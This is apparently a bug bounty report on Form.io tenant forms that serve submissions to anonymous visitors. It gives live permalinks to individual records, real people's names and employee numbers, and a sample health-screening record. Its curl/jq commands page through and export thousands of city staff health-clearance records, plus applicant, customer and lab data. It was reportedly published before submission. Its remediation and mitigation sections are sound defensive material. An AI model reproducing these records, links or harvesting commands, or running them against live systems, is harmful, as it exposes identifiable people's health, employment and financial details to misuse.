# Form.io — Unauthenticated PII Exposure in Tenant Form Submissions

![Severity](https://img.shields.io/badge/Severity-High-red)
![CVSS](https://img.shields.io/badge/CVSS_3.1-7.5-orange)
![Scope](https://img.shields.io/badge/Scope-*.form.io-blue)
![Authentication](https://img.shields.io/badge/Auth-None-brightgreen)

| | |
|---|---|
| **Program / scope** | Form.io bug bounty — wildcard `*.form.io` (all subdomains) |
| **Affected class** | Broken access control → sensitive data exposure (CWE-200 / CWE-359) |
| **Severity** | **High** — CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` = **7.5** |
| **Researchers** | [Pallavii5](https://github.com/Pallavii5), Palalvi |
| **Date** | 2026-12-13 |
| **Status** | Ready to submit |
| **Evidence** | [`evidence/`](evidence/) · [`poc.sh`](poc.sh) |

---

 > 🔐 **Platform bug — 2FA bypass via password-reset token:** [platform-2fa/README.md](platform-2fa/README.md)
> 🏆 **Final submission report — Critical PII leak, all screenshots + bounty request:** [HACKERONE-REPORT.md](HACKERONE-REPORT.md)
> 🖼 **Illustrated draft (all screenshots + PoC images):** [DRAFT-REPORT.md](DRAFT-REPORT.md)
> 🔬 **Technical analysis (what happened / root cause / request flow):** [TECHNICAL-REPORT.md](TECHNICAL-REPORT.md)

## 1. Quick links — see the data directly

Every link is **unauthenticated**. Open in a browser or `curl`; all return `200` with JSON.

### Access documents (public role + form matrix)

| Project | Direct URL |
|---|---|
| `sfds.form.io` | https://sfds.form.io/access |
| `s9.form.io` | https://s9.form.io/access |
| `nufsmbsa.form.io` | https://nufsmbsa.form.io/access |
| `carelogic.form.io` | https://carelogic.form.io/access |

### Live data endpoints

| Data | Records | Direct URL |
|---|---|---|
| SF staff health screening | **5,601** | https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000 |
| Cannabis grant applicants | **91** | https://sfds.form.io/cannabisgrantapplication/submission?limit=100 |
| Vaccine signups | **2** | https://sfds.form.io/vaccine-signups/submission?limit=10 |
| s9 users (names/emails) | 1 | https://s9.form.io/s9demouserform/submission |
| s9 users (2nd form) | 1 | https://s9.form.io/cpuserform/submission |
| s9 salesperson reports | 1 | https://s9.form.io/hoereports/submission |
| s9 customer orders | 2 | https://s9.form.io/hoe/order/submission |
| Northwestern lab PI data | 4 | https://nufsmbsa.form.io/bsalabdatabase/submission |
| CareLogic user emails | 3 | https://carelogic.form.io/user/submission |

### Sample record permalinks (clickable proof)

| Record | Direct URL |
|---|---|
| SF health — Guevara / Steve | https://sfds.form.io/checkyourhealthforcitystaffv2/submission/608326073aaba79d425bebfe |
| SF health — record 2 | https://sfds.form.io/checkyourhealthforcitystaffv2/submission/61ba0f45d71f902a787cec7f |
| SF health — record 3 | https://sfds.form.io/checkyourhealthforcitystaffv2/submission/61ba0f4ae72516cef9b95ed0 |
| Cannabis — Langford Brown | https://sfds.form.io/cannabisgrantapplication/submission/5f88b277658daf0eeab36c0f |
| Cannabis — record 2 | https://sfds.form.io/cannabisgrantapplication/submission/5f88bc07b9603750718eceb3 |
| Vaccine — Henry Jiang | https://sfds.form.io/vaccine-signups/submission/600b1169dc7abd2f078518bc |
| Vaccine — record 2 | https://sfds.form.io/vaccine-signups/submission/60fb4a5300ca87dd26517171 |
| s9 — Juan Sanchez | https://s9.form.io/s9demouserform/submission/5dfd35bc6c404f2596e2ac9e |
| NU lab — Surmeier, Jim | https://nufsmbsa.form.io/bsalabdatabase/submission/61927913dce533363a5ca363 |
| NU lab — record 2 | https://nufsmbsa.form.io/bsalabdatabase/submission/619279fadce533741d5cc68e |
| CareLogic — user 1 | https://carelogic.form.io/user/submission/5d08dd020952e421e0f41240 |
| CareLogic — user 2 | https://carelogic.form.io/user/submission/5d08dd110952e47557f41244 |
| CareLogic — user 3 | https://carelogic.form.io/user/submission/5d4999e0dc9359fe1a1fc0a0 |

---

## 2. Summary

Several tenant projects under `*.form.io` expose their form submissions to **unauthenticated** visitors. A plain `GET` to the submission API returns full records, including names, emails, phone numbers, employee IDs, work locations, health-screening answers, and business/financial data.

The exposure is caused by each form's **Submission Access → Read All** rule including the project's **Anonymous** role. Form.io enforces the rule correctly; the data is public because the forms are configured that way. Because `GET /access` is public and publishes these rules, the affected forms are trivial to discover.

Confirmed at the time of testing: **5,706+ records across four tenants**, including **5,601 City of San Francisco staff health-screening records**.

---

## 3. Findings at a glance

| # | Asset | Form | Records | Data class | Severity |
|---|---|---|---|---|---|
| 1 | `sfds.form.io` | `checkyourhealthforcitystaffv2` | **5,601** | Employee names, employee numbers, departments, work locations, health clearance | High |
| 2 | `sfds.form.io` | `cannabisgrantapplication` | **91** | Applicant name, email, phone, business address, tax number, finances | High |
| 3 | `sfds.form.io` | `vaccine-signups` | **2** | Name, email, phone, job, ZIP, age, health risk, insurance | Medium |
| 4 | `s9.form.io` | `s9demouserform`, `cpuserform`, `hoereports`, `hoe/order` | **5** | Names, emails, customer address/phone, Drive/Airtable IDs | Medium |
| 5 | `nufsmbsa.form.io` | `bsalabdatabase` | **4** | PI names, PI emails, rooms, research admins, chart strings | Medium |
| 6 | `carelogic.form.io` | `user` | **3** | User emails | Low |

Total: **5,706 records**.

---

## 4. Affected assets and exact rules

Each project's `GET /access` publishes the `submissionAccess` matrix. The `read_all` rule below includes the **Anonymous** role, so unauthenticated requests receive it.

| Project | Anonymous role ID | Rule responsible |
|---|---|---|
| `sfds.form.io` | `5e6febe6392a754cb3cf954d` | `{"type":"read_all","roles":["5e6febe6392a754cb3cf954d"]}` |
| `s9.form.io` | `5a24458eb2958800016271d1` | `read_all` includes `5a24458eb2958800016271d1` |
| `nufsmbsa.form.io` | `6070af9e8b7b915ae22012e1` | `read_all` includes `6070af9e8b7b915ae22012e1` |
| `carelogic.form.io` | `5cf7c4c6836bafb8d6b3717b` | `read_all` includes `5cf7c4c6836bafb8d6b3717b` |

### Root cause

```json
{
  "type": "read_all",
  "roles": ["5e6febe6392a754cb3cf954d"]   // the project's anonymous role
}
```

Requests without a JWT are treated as anonymous and receive that role, so `GET /{form}/submission` returns every submission. The `/access` document is public, which makes the rule and form paths discoverable without guessing.

---

## 5. Proof of concept

All requests are **unauthenticated** — no cookie, token, or header.

### 5.1 Confirm the anonymous role and rule

```bash
curl -s https://sfds.form.io/access | jq '.roles.anonymous'
# {"_id":"5e6febe6392a754cb3cf954d","title":"Anonymous","default":true}

curl -s https://sfds.form.io/access \
  | jq '.forms["checkyourhealthforcitystaffv2"].submissionAccess'
```

### 5.2 Fetch submissions anonymously

```bash
curl -s 'https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=3' | jq .
```

Example record (trimmed):

```json
{
  "panel2Department1": "dpwGsaPublicWorks",
  "panel2Firstname": "Guevara",
  "panel2PanelLastName": "Steve",
  "panel2DsWnumber": "210510",
  "panel2Division1": "Division of Survey",
  "panel7FieldsetAddressline1": "49SVN  3rd Floor",
  "cleartowork": "yes"
}
```

Direct permalink for that record:
https://sfds.form.io/checkyourhealthforcitystaffv2/submission/608326073aaba79d425bebfe

### 5.3 Count the records (paging)

`limit` caps at 1000, so page with `skip`:

```bash
for s in 0 1000 2000 3000 4000 5000; do
  curl -s "https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000&skip=$s" \
    | jq 'length'
done
# 1000 1000 1000 1000 1000 601  → 5,601 records
```

### 5.4 Extract the PII as TSV

```bash
curl -s 'https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000' \
| jq -r '.[] | [.data.panel2Firstname, .data.panel2PanelLastName,
                 .data.panel2DsWnumber, .data.panel2Department1,
                 .data.panel7FieldsetAddressline1, .data.cleartowork] | @tsv'
```

### 5.5 Generate a direct URL for every record

```bash
for s in 0 1000 2000 3000 4000 5000; do
  curl -s "https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000&skip=$s" \
    | jq -r '.[]._id'
done | sed 's#^#https://sfds.form.io/checkyourhealthforcitystaffv2/submission/#'
# 5,601 clickable record URLs
```

### 5.6 Other affected forms (direct)

```bash
# 91 cannabis grant applicants
curl -s 'https://sfds.form.io/cannabisgrantapplication/submission?limit=100' | jq '{count:length, first:.[0].data}'

# vaccine signups
curl -s 'https://sfds.form.io/vaccine-signups/submission' | jq '.[0].data'

# s9 users (names + emails)
curl -s 'https://s9.form.io/s9demouserform/submission' | jq '.[0].data'

# s9 customer orders (address + phone)
curl -s 'https://s9.form.io/hoe/order/submission' | jq '.[0].data'

# Northwestern lab PI data
curl -s 'https://nufsmbsa.form.io/bsalabdatabase/submission' | jq '.[0].data'

# CareLogic user emails
curl -s 'https://carelogic.form.io/user/submission' | jq '.[].data'
```

### 5.7 Prove it is anonymous

None of the commands above set `x-jwt-token`, cookies, or an `Authorization` header. Removing `jq` still returns HTTP `200` with the JSON array. The evidence files in [`evidence/`](evidence/) were captured with the same plain `curl` calls.

---

## 6. Data fields per form

| Form | Fields exposed |
|---|---|
| `checkyourhealthforcitystaffv2` | `panel2Firstname`, `panel2PanelLastName`, `panel2DsWnumber` (employee ID), `panel2Department1`, `panel2Division1`, `panel7FieldsetAddressline1` (work location), `cleartowork`, `panel4HiddenNotOkToWork` |
| `cannabisgrantapplication` | applicant first/last name, email, phone, legal business name, DBA, business address, ownership %, tax number, licence types, rent/financial plans |
| `vaccine-signups` | name, email, phone, job, ZIP, age, COVID risk answers, insurance carrier, preferred language |
| `s9demouserform` / `cpuserform` | first name, last name, email, role |
| `hoereports` | salesperson name/email, Google Drive file IDs, Airtable base IDs |
| `hoe/order` | customer name, address, city, state, ZIP, phone, order total |
| `bsalabdatabase` | PI name, PI email, department, building/room, research admins, chart strings, DCAM |
| `carelogic user` | email |

---

## 7. Impact

- **5,601 employees'** names, employee numbers, departments, divisions, work locations, and health-clearance status are harvestable in minutes.
- **91 cannabis grant applicants'** names, emails, phones, business addresses, tax numbers, and financial plans are exposed.
- Vaccine signups expose **health-risk answers and insurance carriers**.
- University lab data exposes PI emails, room numbers, and internal chart strings.
- No authentication or account is needed, so the data is trivially scriptable and can be joined with other datasets (phishing, spam, identity correlation).
- The records include **employee health information**, which is sensitive under privacy regimes such as CCPA/CPRA (and GDPR where applicable); this is a data-protection issue, not just a technical one.

---

## 8. Reproduction steps

1. Open a terminal (no session required).
2. Run `curl -s https://sfds.form.io/access | jq '.roles.anonymous'` — confirms the anonymous role exists.
3. Open https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=3 — returns 3 health-screening records.
4. Page with `?limit=1000&skip=0..5000` — confirms 5,601 records.
5. Open https://sfds.form.io/cannabisgrantapplication/submission?limit=100 (91) and https://sfds.form.io/vaccine-signups/submission (2).
6. Open the s9, nufsmbsa, and carelogic endpoints listed in §1.
7. Optionally open any sample permalink in §1 — each returns a single record without auth.

A ready-to-run script is provided as [`poc.sh`](poc.sh).

---

## 9. Remediation

### 9.1 Per-form (recommended)

In the Form.io project builder: **Form → Access → Submissions → Read All** → replace *Anonymous* with *Authenticated* (or a specific role). Keep **Read Own** if users should still see their own submissions.

### 9.2 Via the admin API

```bash
# 1. read the form as a project administrator
curl -s -H "x-jwt-token: $TOKEN" \
  "https://sfds.form.io/form/<FORM_ID>" -o form.json

# 2. point read_all at the authenticated role only
jq --arg auth "<AUTHENTICATED_ROLE_ID>" \
  '(.submissionAccess[] | select(.type=="read_all") | .roles) = [$auth]' \
  form.json > form.fixed.json

# 3. save it
curl -s -X PUT -H "x-jwt-token: $TOKEN" -H "Content-Type: application/json" \
  "https://sfds.form.io/form/<FORM_ID>" -d @form.fixed.json
```

### 9.3 Verify the fix

```bash
curl -s https://sfds.form.io/access \
  | jq '.forms["checkyourhealthforcitystaffv2"].submissionAccess'

curl -s 'https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1'
# expect 401 Unauthorized without a token
```

---

## 10. Mitigation (if the access change must wait)

- **Data minimisation:** remove or mask fields that do not need to be public (employee number, room/floor, phone, financial details).
- **Separate public and private forms:** keep a public "status lookup" form with a minimal schema and a private collection form for full records.
- **Monitor:** alert on submission-API `200`s from unauthenticated clients for forms expected to be private.
- **Audit other tenants:** run the §5.1 discovery query across the wildcard; the same pattern is present on several projects.

---

## 11. References

- Form.io access control (Submission Access / roles): <https://help.form.io/userguide/forms/form-settings>
- Form.io API (`/access`, `/form/:id/submission`): <https://apidocs.form.io/>
- CWE-200: Exposure of Sensitive Information to an Unauthorized Actor
- CWE-359: Exposure of Private Personal Information to an Unauthorized Actor

---

## 12. Appendix — evidence files

| File | Contents |
|---|---|
| [`evidence/sfds-health-sample.json`](evidence/sfds-health-sample.json) | 3 health-screening records |
| [`evidence/sfds-cannabis-sample.json`](evidence/sfds-cannabis-sample.json) | 2 cannabis applicant records |
| [`evidence/sfds-vaccine-sample.json`](evidence/sfds-vaccine-sample.json) | 2 vaccine signup records |
| [`evidence/s9-user-sample.json`](evidence/s9-user-sample.json) | 1 s9 user record |
| [`evidence/nufsmbsa-lab-sample.json`](evidence/nufsmbsa-lab-sample.json) | 2 lab PI records |
| [`evidence/carelogic-user-sample.json`](evidence/carelogic-user-sample.json) | 3 user email records |

These records were publicly accessible at the time of testing and are reproduced as proof.

---

## 13. Timeline

| Date | Event |
|---|---|
| 2026-12-12 | Discovery during wildcard recon (`*.form.io`) |
| 2026-12-13 | Confirmed counts and evidence; report prepared |
| 2026-12-13 | Published proof report |

*Researcher: Pallavii5 · scope: `*.form.io` wildcard · tests were read-only GET requests.*
